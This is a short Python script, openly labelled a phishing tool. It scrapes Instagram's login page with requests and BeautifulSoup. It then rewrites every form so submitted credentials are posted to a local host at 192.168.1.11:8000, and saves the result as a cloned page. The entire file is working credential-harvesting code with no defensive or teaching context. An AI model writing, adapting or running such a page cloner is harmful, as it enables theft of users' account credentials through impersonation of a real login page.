from bs4 import BeautifulSoup
import requests

def create_clean_phishing_page():
    URL = "https://www.instagram.com/accounts/login/"
    headers = {
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
    }
    
    try:
        response = requests.get(URL, headers=headers)
        bs = BeautifulSoup(response.text, "lxml")
       
        forms = bs.find_all("form")
        for form in forms:
            form["action"] = "http://192.168.1.11:8000"
            form["method"] = "post"
        
      
        with open("instagram_clean.html", "w", encoding="utf-8") as f:
            f.write(str(bs))
        
        print("[+] Clean Instagram phishing page created")
        
    except Exception as e:  
        print(f"[-] Error: {e}")

if __name__ == "__main__":
    create_clean_phishing_page()